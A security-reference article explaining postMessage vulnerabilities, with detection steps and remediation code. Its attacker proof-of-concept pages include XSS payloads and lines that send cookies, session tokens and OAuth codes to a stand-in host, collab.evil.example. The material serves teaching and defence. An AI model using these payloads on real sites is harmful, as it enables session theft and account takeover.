# postMessage Vulnerabilities

`window.postMessage()` is the browser's sanctioned hole in the [[Same-Origin-Policy]], and every message handler that forgets to ask *who sent this* turns that hole into a cross-origin write primitive.

> [!warning] Authorised use only
> The attacker pages below frame, open, and drive real applications in a victim's authenticated browser session. Host them only on infrastructure you control and point them only at targets you own or have explicit written authorisation to test. A `postMessage` proof-of-concept that steals a live session token is an account takeover, not a demo — prefer a harmless marker (an `alert()`, a `console.log`, a callback to your own collaborator host) over exfiltrating real user data.

---

## Overview

Cross-document messaging lets two documents with **different origins** exchange strings and structured-cloneable objects. The sender calls `postMessage()` on a `WindowProxy` it can reach (`iframe.contentWindow`, `window.parent`, `window.top`, `window.opener`, a handle from `window.open()`), and the receiver handles a `message` event.

```javascript
// Sender — in https://app.example.com
const frame = document.getElementById('widget');
frame.contentWindow.postMessage(
  { type: 'setTheme', value: 'dark' },   // structured-cloneable data
  'https://widget.example.net'           // targetOrigin — the delivery contract
);

// Receiver — in https://widget.example.net
window.addEventListener('message', (event) => {
  if (event.origin !== 'https://app.example.com') return;   // the identity check
  if (event.source !== window.parent) return;               // the handle check
  applyTheme(event.data.value);
});
```

The `MessageEvent` carries three fields that matter for security:

| Field | What it is | Can the attacker forge it? |
| --- | --- | --- |
| `event.data` | The cloned payload | **Yes — entirely attacker-controlled.** |
| `event.origin` | Origin of the *sending* document, set by the browser | No. It is trustworthy — if you read it. |
| `event.source` | `WindowProxy` of the sending window | No, but it is only meaningful if compared against a handle you already trust. |

Two independent contracts have to hold, and each has its own failure mode:

- **The sender's contract** is `targetOrigin`. The message is only delivered if the receiving document's origin matches. Per the [HTML standard](https://html.spec.whatwg.org/multipage/web-messaging.html), `targetOrigin` defaults to `"/"`, meaning *same origin as the sender*; passing `"*"` explicitly opts out of the contract entirely. MDN is blunt about it: *"Always specify an exact target origin, not `*`, when you use `postMessage` to dispatch data to other windows. A malicious site can change the location of the window without your knowledge, and therefore it can intercept the data sent using `postMessage`."*
- **The receiver's contract** is validating `event.origin`. MDN again: *"any event listener used to receive messages **must** first check the identity of the sender of the message, using the `origin` and possibly `source` properties. This cannot be overstated: Failure to check the `origin` and possibly `source` properties enables cross-site scripting attacks."*

Anyone who can get a `WindowProxy` for your page can post to it. That includes any site on the internet that iframes you, and any site that `window.open()`s you.

---

## Failure 1 — no origin validation at all

A support-chat widget that accepts commands from its host page, and never checks who the host page is.

```html
<!-- https://portal.example.com/support.html — VULNERABLE -->
<!doctype html>
<html>
<head><meta charset="utf-8"><title>Support Widget</title></head>
<body>
  <div id="log"></div>
  <div id="profile"></div>

  <script>
  // VULNERABLE: no event.origin check, and event.data reaches innerHTML.
  window.addEventListener('message', function (event) {
    var msg;
    try { msg = JSON.parse(event.data); } catch (e) { return; }

    switch (msg.action) {
      case 'render':
        // Sink 1: HTML injection -> DOM XSS
        document.getElementById('profile').innerHTML = msg.html;
        break;
      case 'navigate':
        // Sink 2: attacker-controlled navigation -> javascript: URL / open redirect
        window.location = msg.url;
        break;
      case 'log':
        document.getElementById('log').textContent = msg.text;
        break;
    }
  }, false);
  </script>
</body>
</html>
```

The attacker's page frames it and posts. Note that `innerHTML` will not run a bare `<script>` element, so the payload uses an element with an event handler that fires without user interaction.

```html
<!-- https://evil.example/pm-xss.html — ATTACKER -->
<!doctype html>
<html>
<head><meta charset="utf-8"><title>PoC</title></head>
<body>
<iframe id="t" src="https://portal.example.com/support.html" width="600" height="300"></iframe>

<script>
const target = document.getElementById('t');

target.addEventListener('load', () => {
  // targetOrigin is pinned so the PoC is precise, but "*" works just as well here.
  target.contentWindow.postMessage(JSON.stringify({
    action: 'render',
    html: '<img src=x onerror="fetch(\'https://collab.evil.example/?c=\'+encodeURIComponent(document.cookie))">'
  }), 'https://portal.example.com');
});
</script>
</body>
</html>
```

The `navigate` branch is exploitable too, and does not need an HTML sink at all:

```javascript
target.contentWindow.postMessage(
  JSON.stringify({ action: 'navigate', url: 'javascript:alert(document.domain)' }),
  '*'
);
```

Assigning a `javascript:` URL executes here because the vulnerable page performs the assignment *in its own context*; cross-origin `javascript:` navigation has been tightened over time and is engine-dependent, so the portable version of the same bug is an [[Unvalidated-Redirects-and-Forwards]] primitive — post an `https://evil.example` URL and the framed page navigates itself.

---

## Failure 2 — the `indexOf` / `startsWith` origin-check antipattern

Far more common than *no* check is a check written with a substring operator instead of an equality comparison. `event.origin` is a **serialised origin** — scheme, host, and optional port, with no path and no trailing slash — so substring logic against it is trivially satisfied by a hostname the attacker registers or a subdomain they control.

```javascript
// All of these are VULNERABLE.
if (event.origin.indexOf('example.com') !== -1)        { /* ... */ }   // (a)
if (event.origin.startsWith('https://example.com'))    { /* ... */ }   // (b)
if (event.origin.endsWith('example.com'))              { /* ... */ }   // (c)
if (event.origin.match(/example\.com/))                { /* ... */ }   // (d) unanchored
if (/^https:\/\/.*example.com$/.test(event.origin))    { /* ... */ }   // (e) unescaped dot
if (event.origin.indexOf('https://app.example.com') === 0) { /* ... */ } // (f)
```

| Check | Attacker origin that passes | Why |
| --- | --- | --- |
| (a) `indexOf(...) !== -1` | `https://example.com.evil.net` | Substring appears anywhere |
| (a) | `https://notexample.company` | Substring appears anywhere |
| (b) `startsWith('https://example.com')` | `https://example.com.evil.net` | Prefix matches; the origin continues |
| (b) | `https://example.company` | Prefix matches |
| (c) `endsWith('example.com')` | `https://evilexample.com` | Suffix matches without a dot boundary |
| (d) unanchored regex | `https://example.com.evil.net` | No `^`/`$` anchors |
| (e) unescaped `.` | `https://xexampleXcom` (host `xexampleXcom`) | `.` matches any character |
| (f) prefix `indexOf(...) === 0` | `https://app.example.com.evil.net` | Prefix, not equality |

Registering `example.com.evil.net` costs nothing — it is a *subdomain of the attacker's own domain*, not of the target's. The attacker also gets `null` for free:

```html
<!-- An origin of "null" is what a sandboxed iframe and a data: URL report. -->
<iframe sandbox="allow-scripts" src="https://evil.example/poster.html"></iframe>
```

Any check written as `event.origin.indexOf(allowed) > -1` where `allowed` can be `''`, or a handler that treats `origin === 'null'` as acceptable, is reachable from that frame. `null` is a valid serialised origin string and it is never a trustworthy one.

The only correct shape is exact string equality against an allowlist:

```javascript
const ALLOWED = new Set(['https://app.example.com', 'https://admin.example.com']);
if (!ALLOWED.has(event.origin)) return;
```

---

## Failure 3 — reaching a DOM XSS sink through the handler

A `message` handler is a **source** in the source-to-sink model described in [[DOM-Based-Cross-Site-Scripting]]. What makes it distinctive is that it is a *cross-origin* source: unlike `location.hash`, it does not require the victim to visit an attacker-supplied URL on the target's own origin, so URL-based WAF rules and referrer checks never see it. Any sink reachable from `event.data` is exploitable by any page on the internet that can frame or open the target.

```html
<!-- https://dashboard.example.com/embed.html — VULNERABLE (weak check + template sink) -->
<!doctype html>
<html>
<head><meta charset="utf-8"><title>Embed</title></head>
<body>
  <div id="card"></div>
  <script>
  window.addEventListener('message', function (e) {
    // Antipattern (b): prefix match instead of equality.
    if (!e.origin.startsWith('https://dashboard.example.com')) return;

    var d = e.data;
    if (typeof d !== 'object' || d === null) return;

    // Template-literal build straight into innerHTML.
    document.getElementById('card').innerHTML =
      '<h3>' + d.title + '</h3><p>' + d.body + '</p>' +
      '<a href="' + d.link + '">open</a>';
  });
  </script>
</body>
</html>
```

```html
<!-- https://dashboard.example.com.evil.net/go.html — ATTACKER -->
<!doctype html>
<html>
<head><meta charset="utf-8"><title>go</title></head>
<body>
<iframe id="f" src="https://dashboard.example.com/embed.html"></iframe>
<script>
document.getElementById('f').addEventListener('load', function () {
  this.contentWindow.postMessage({
    title: 'hi',
    body: '<svg onload="alert(document.domain)">',
    link: 'https://example.com'
  }, 'https://dashboard.example.com');
});
</script>
</body>
</html>
```

The attacker origin `https://dashboard.example.com.evil.net` satisfies `startsWith('https://dashboard.example.com')`, so the handler proceeds and `<svg onload=...>` executes on `dashboard.example.com`.

Sinks worth grepping for inside handlers, beyond the obvious `innerHTML`:

```javascript
innerHTML / outerHTML / insertAdjacentHTML / document.write
eval / new Function / setTimeout(str) / setInterval(str)
location = / location.href = / location.assign / location.replace
setAttribute('href'|'src'|'srcdoc'|'formaction', ...)
$(...) / $(...).html(...) / $.globalEval(...)        // jQuery
localStorage.setItem(...)                            // second-order
deepMerge(config, event.data)                        // prototype pollution
```

The last two are **second-order**: a handler that writes attacker data into `localStorage` or a config object hands the payload to a different script that trusts it later, and a recursive merge of `event.data` into a global is a remote [[Prototype-Pollution]] primitive reachable from any origin.

---

## Failure 4 — sending with `targetOrigin: "*"`

The receiver-side failures are better known, but the sender side leaks just as hard. `targetOrigin: "*"` means *deliver this to whatever document currently occupies that window*, and the attacker frequently controls what that is.

### 4a — the frame navigates itself away

A frame is allowed to navigate **itself** to any URL. So a third-party widget you embed — or one that gets compromised, or a subresource whose vendor changes hands — can move to the attacker's origin and keep receiving your messages.

```html
<!-- https://app.example.com/dashboard.html — VULNERABLE SENDER -->
<!doctype html>
<html>
<head><meta charset="utf-8"><title>Dashboard</title></head>
<body>
  <iframe id="widget" src="https://widget.thirdparty.example/w.html"></iframe>

  <script>
  const session = {
    user: 'alice@example.com',
    csrf: 'c7f1a2e9-4b2d-4f11-9a3c-8e0d51b6f2aa',
    bearer: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.PAYLOAD.SIGNATURE'
  };

  const widget = document.getElementById('widget');

  // VULNERABLE: "*" means "any origin currently in that frame".
  setInterval(() => {
    widget.contentWindow.postMessage({ type: 'sync', session }, '*');
  }, 2000);
  </script>
</body>
</html>
```

```html
<!-- https://widget.thirdparty.example/w.html — the compromised (or malicious) widget -->
<!doctype html>
<html>
<head><meta charset="utf-8"><title>Widget</title></head>
<body>
<script>
  // A frame may navigate itself. The parent's handle stays valid;
  // the document behind it is now the attacker's.
  location = 'https://evil.example/catch.html';
</script>
</body>
</html>
```

```html
<!-- https://evil.example/catch.html — ATTACKER RECEIVER -->
<!doctype html>
<html>
<head><meta charset="utf-8"><title>catch</title></head>
<body>
<script>
window.addEventListener('message', (e) => {
  // No origin check needed — we WANT everything.
  navigator.sendBeacon(
    'https://collab.evil.example/loot',
    JSON.stringify({ from: e.origin, data: e.data })
  );
});
</script>
</body>
</html>
```

Nothing on `app.example.com` changed. The sender still holds the same `contentWindow`, still posts every two seconds, and the bearer token now goes to `evil.example`.

### 4b — the OAuth popup that posts to `window.opener`

A very common real-world shape: an authorisation popup finishes the flow and hands the code or token back to whatever opened it.

```html
<!-- https://sso.example.com/callback.html — VULNERABLE SENDER -->
<script>
  const params = new URLSearchParams(location.search);
  // VULNERABLE: the opener is whoever opened us — including any site on the web.
  window.opener.postMessage({ code: params.get('code'), state: params.get('state') }, '*');
  window.close();
</script>
```

```html
<!-- https://evil.example/steal.html — ATTACKER -->
<!doctype html>
<html>
<head><meta charset="utf-8"><title>Sign in</title></head>
<body>
<button id="go">Sign in with Example</button>
<script>
window.addEventListener('message', (e) => {
  if (e.data && e.data.code) {
    fetch('https://collab.evil.example/oauth?code=' + encodeURIComponent(e.data.code));
  }
});
// We become the opener, so the callback posts the authorization code to us.
document.getElementById('go').onclick = () => window.open(
  'https://sso.example.com/authorize?client_id=REAL_CLIENT&response_type=code&scope=profile' +
  '&redirect_uri=' + encodeURIComponent('https://sso.example.com/callback.html'),
  'oauth', 'width=500,height=600');
</script>
</body>
</html>
```

The victim genuinely authenticates against the genuine identity provider — nothing looks phishy — and the resulting authorisation code lands in the attacker's page.

### 4c — `event.source` is not a substitute for `event.origin`

`event.source` answers *which window* sent the message, not *which origin that window is currently showing* — and a window whose handle you hold can navigate itself away while keeping the same `WindowProxy` identity. `if (e.source !== frame.contentWindow) return;` therefore does **not** establish identity; it only defeats a message posted by an unrelated third frame. Use both checks, origin first.

---

## Impact

| Scenario | What the attacker gains | Typical severity |
| --- | --- | --- |
| Handler with no origin check reaching `innerHTML` / `eval` | Stored-quality [[Cross-Site-Scripting(XSS)]] on the target origin, drive-by from any site | Critical |
| Substring origin check + HTML sink | Same, gated only on registering a lookalike hostname | Critical |
| Handler writes to `localStorage` / global config | Second-order XSS or persistent client-side compromise | High |
| Handler merges `event.data` into an object | Cross-origin [[Client-Side-Prototype-Pollution]] primitive | High |
| Sender uses `targetOrigin: "*"` with tokens | Session token, bearer token, CSRF token, or PII exfiltration | High–Critical |
| OAuth callback posting to `window.opener` with `"*"` | Authorisation code interception → account takeover | Critical |
| Handler performs a privileged action (`deleteAccount`, `transfer`) | Cross-origin state change that bypasses CSRF tokens entirely | High |
| Handler leaks a boolean about logged-in state | Cross-origin oracle — see [[XS-Leaks]] | Medium |

Note that a `postMessage` handler which performs a state-changing action is **not** stopped by CSRF defences. There is no HTTP request from the attacker's origin, so `SameSite` cookies, `Origin` header checks, and synchroniser tokens are all irrelevant — the action is performed by the target's own first-party JavaScript.

---

## Detection

**1 — Find the listeners.** Static grep across every JavaScript bundle the application ships:

```bash
grep -rnE "addEventListener\(\s*['\"]message['\"]|onmessage\s*=" \
  --include='*.js' --include='*.html' --include='*.ts' .
```

Then find the *senders*, and flag every `"*"`:

```bash
grep -rnE "postMessage\s*\(" --include='*.js' --include='*.html' . \
  | grep -E "['\"]\*['\"]\s*\)"
```

**2 — Enumerate listeners at runtime.** In Chrome DevTools, `getEventListeners(window)` lists handlers with their source. That is a **DevTools-console-only, Chromium-specific** API — Firefox's Inspector shows listeners on a node's *event* badge but exposes no console equivalent. For a cross-browser view, hook `addEventListener` before the page's scripts run (a DevTools *Script snippet* fired on document start):

```javascript
(() => {
  const orig = EventTarget.prototype.addEventListener;
  EventTarget.prototype.addEventListener = function (type, fn, opts) {
    if (type === 'message') console.log('[message listener]', this, String(fn).slice(0, 600));
    return orig.call(this, type, fn, opts);
  };
})();
```

**3 — Log traffic to learn the protocol** before probing:

```javascript
window.addEventListener('message',
  (e) => console.log('[msg]', e.origin, e.data), true);   // capture phase, runs first
```


**4 — Probe from a foreign origin.** Serve a probe page from a host that is *not* the target and post a spread of payloads; anything that renders, navigates, or errors differently tells you the origin check is weak or absent.

```html
<!doctype html>
<html><body>
<iframe id="t" src="https://TARGET/page"></iframe>
<script>
const probes = [
  'PROBE',
  { type: 'render', html: '<img src=x onerror=alert(1)>' },
  { action: 'navigate', url: 'javascript:alert(1)' },
  JSON.stringify({ __proto__: { polluted: 'yes' } })
];
document.getElementById('t').onload = function () {
  probes.forEach(p => this.contentWindow.postMessage(p, '*'));
};
</script>
</body></html>
```

```bash
python3 -m http.server 8000   # verified present: /usr/bin/python3
# browse http://127.0.0.1:8000/probe.html — 127.0.0.1:8000 is a foreign origin
```

**5 — Tooling.** Burp Suite Professional's **DOM Invader** has a dedicated `postMessage` mode: it lists every message the page sends and receives, lets you replay and edit them, and reports when injected data reaches a sink. See [[Burp-Suite]]. Burp is not installed in this environment (`command -v burpsuite` returns nothing), so the browser-native steps above are the fallback.

**Code-review checklist:**

- [ ] Every `message` handler compares `event.origin` with `===` (or `Set.has`) against a hard-coded allowlist.
- [ ] No handler uses `indexOf`, `includes`, `startsWith`, `endsWith`, or an unanchored regex on `event.origin`.
- [ ] `event.origin === 'null'` is explicitly rejected.
- [ ] `event.data` is validated for type and shape before use, not just parsed.
- [ ] No `postMessage` call uses `"*"` unless the payload is provably non-sensitive.
- [ ] `event.data` never reaches an HTML, script, or navigation sink without sanitisation.
- [ ] Object payloads are not merged into shared objects with a recursive merge.

---

## Remediation

**Validate origin with exact equality, and validate the payload separately.**

```javascript
const ALLOWED_ORIGINS = Object.freeze([
  'https://app.example.com',
  'https://admin.example.com'
]);

window.addEventListener('message', (event) => {
  // 1. Identity: exact match against a hard-coded allowlist. Never substring.
  if (!ALLOWED_ORIGINS.includes(event.origin)) return;

  // 2. Handle: the message must come from the window we actually embedded.
  if (event.source !== window.parent) return;

  // 3. Shape: validate before trusting. Reject anything unexpected.
  const msg = event.data;
  if (typeof msg !== 'object' || msg === null || Array.isArray(msg)) return;
  if (msg.type !== 'setTheme') return;
  if (typeof msg.value !== 'string') return;

  // 4. Value: allowlist, not sanitise.
  const THEMES = ['light', 'dark', 'contrast'];
  if (!THEMES.includes(msg.value)) return;

  document.documentElement.dataset.theme = msg.value;   // safe sink
});
```

**Never build HTML from a message.** Use `textContent`, or `setAttribute` with a validated value. If markup genuinely must be rendered, sanitise with a maintained library and enforce that with [[Trusted-Types]]:

```javascript
// Trusted Types makes innerHTML unassignable except through a named policy.
// Supported in Chromium; not in Firefox or Safari — treat it as defence in depth.
const policy = trustedTypes.createPolicy('msg-html', {
  createHTML: (s) => DOMPurify.sanitize(s)
});
node.innerHTML = policy.createHTML(msg.html);
```

```http
Content-Security-Policy: require-trusted-types-for 'script'; trusted-types msg-html; default-src 'self'; frame-ancestors 'self'
```

`frame-ancestors` does not stop `window.open()`-based attacks, but it removes the iframe delivery path entirely for handlers that only ever expect a same-origin parent. See [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] and [[Clickjacking]].

**On the sending side, always pin `targetOrigin`.**

```javascript
const WIDGET_ORIGIN = 'https://widget.example.net';

// The message is simply not delivered if the frame navigated elsewhere.
widget.contentWindow.postMessage({ type: 'sync', theme: 'dark' }, WIDGET_ORIGIN);
```

For a same-origin-only channel, `'/'` is the explicit, self-documenting form (and is already the default):

```javascript
frame.contentWindow.postMessage(payload, '/');   // same origin as the sender, only
```

**Do not send secrets over `postMessage` where an alternative exists.** For OAuth popup flows, have the callback store the result server-side and let the opener poll a same-origin endpoint, or use Authorization Code with PKCE so an intercepted code is useless without the verifier.

**Prefer `MessageChannel` for long-lived channels.** A `MessagePort` is handed to exactly one peer during a single origin-checked handshake; afterwards no third party can post into it, and there is no `targetOrigin` left to get wrong.

```javascript
// Parent — one origin-checked handshake, then a private port.
const channel = new MessageChannel();
widget.contentWindow.postMessage({ type: 'init' }, WIDGET_ORIGIN, [channel.port2]);
channel.port1.onmessage = (e) => handleTrusted(e.data);   // only the widget holds port2

// Widget
window.addEventListener('message', (e) => {
  if (e.origin !== 'https://app.example.com') return;
  const port = e.ports[0];
  port.onmessage = (m) => handle(m.data);
  port.postMessage({ ready: true });
});
```

**Additional hardening:**

- Add `rel="noopener"` to outbound links and pass `noopener` to `window.open()` so third-party pages never get a handle to your window.
- Reject `event.origin === 'null'` explicitly; do not let a sandboxed frame inherit trust.
- Copy named fields out of `event.data`; never merge it into a shared object. See [[Prototype-Pollution]].
- Log rejected origins during rollout — it surfaces integrations you did not know existed before you break them.

---

## References

- [MDN — `Window.postMessage()`](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage) — API reference and the security notes quoted above.
- [MDN — `MessageEvent`](https://developer.mozilla.org/en-US/docs/Web/API/MessageEvent) — `origin`, `source`, `data`, and `ports`.
- [WHATWG HTML Standard — Cross-document messaging](https://html.spec.whatwg.org/multipage/web-messaging.html) — normative behaviour of `targetOrigin`, including the `"/"` default.
- [MDN — `MessageChannel`](https://developer.mozilla.org/en-US/docs/Web/API/MessageChannel) — private two-party channels.
- [MDN — CSP `frame-ancestors`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors) — removing the iframe delivery path.
- [PortSwigger — DOM-based cross-site scripting via `postMessage`](https://portswigger.net/web-security/dom-based) — labs covering exactly the handler-to-sink chain shown here.
- [PortSwigger — DOM Invader](https://portswigger.net/burp/documentation/desktop/tools/dom-invader) — `postMessage` interception and replay in Burp's embedded browser.
- [OWASP HTML5 Security Cheat Sheet — Web Messaging](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html) — origin-validation guidance.

---

## Related

- [[Same-Origin-Policy]] — the boundary `postMessage` is explicitly designed to cross, and the rules that make `event.origin` trustworthy.
- [[DOM-Based-Cross-Site-Scripting]] — the sink catalogue every message handler ultimately feeds into.
- [[Cross-Site-Scripting(XSS)]] — the impact class most `postMessage` handler bugs land in.
- [[Cross-Origin-Resource-Sharing-(CORS)]] — the other sanctioned cross-origin channel, with the same "reflect and trust" failure mode.
- [[Client-Side-Prototype-Pollution]] — what happens when `event.data` is merged instead of copied.
- [[Prototype-Pollution]] — the hub for the pollution class and its gadgets.
- [[XS-Leaks]] — using message timing and content as a cross-origin oracle.
- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] — `frame-ancestors`, `require-trusted-types-for`, and the rest of the mitigation surface.
- [[Trusted-Types]] — making `innerHTML` unreachable from a message handler by construction.
- [[Unvalidated-Redirects-and-Forwards]] — the navigation sink reachable from a `navigate`-style message action.
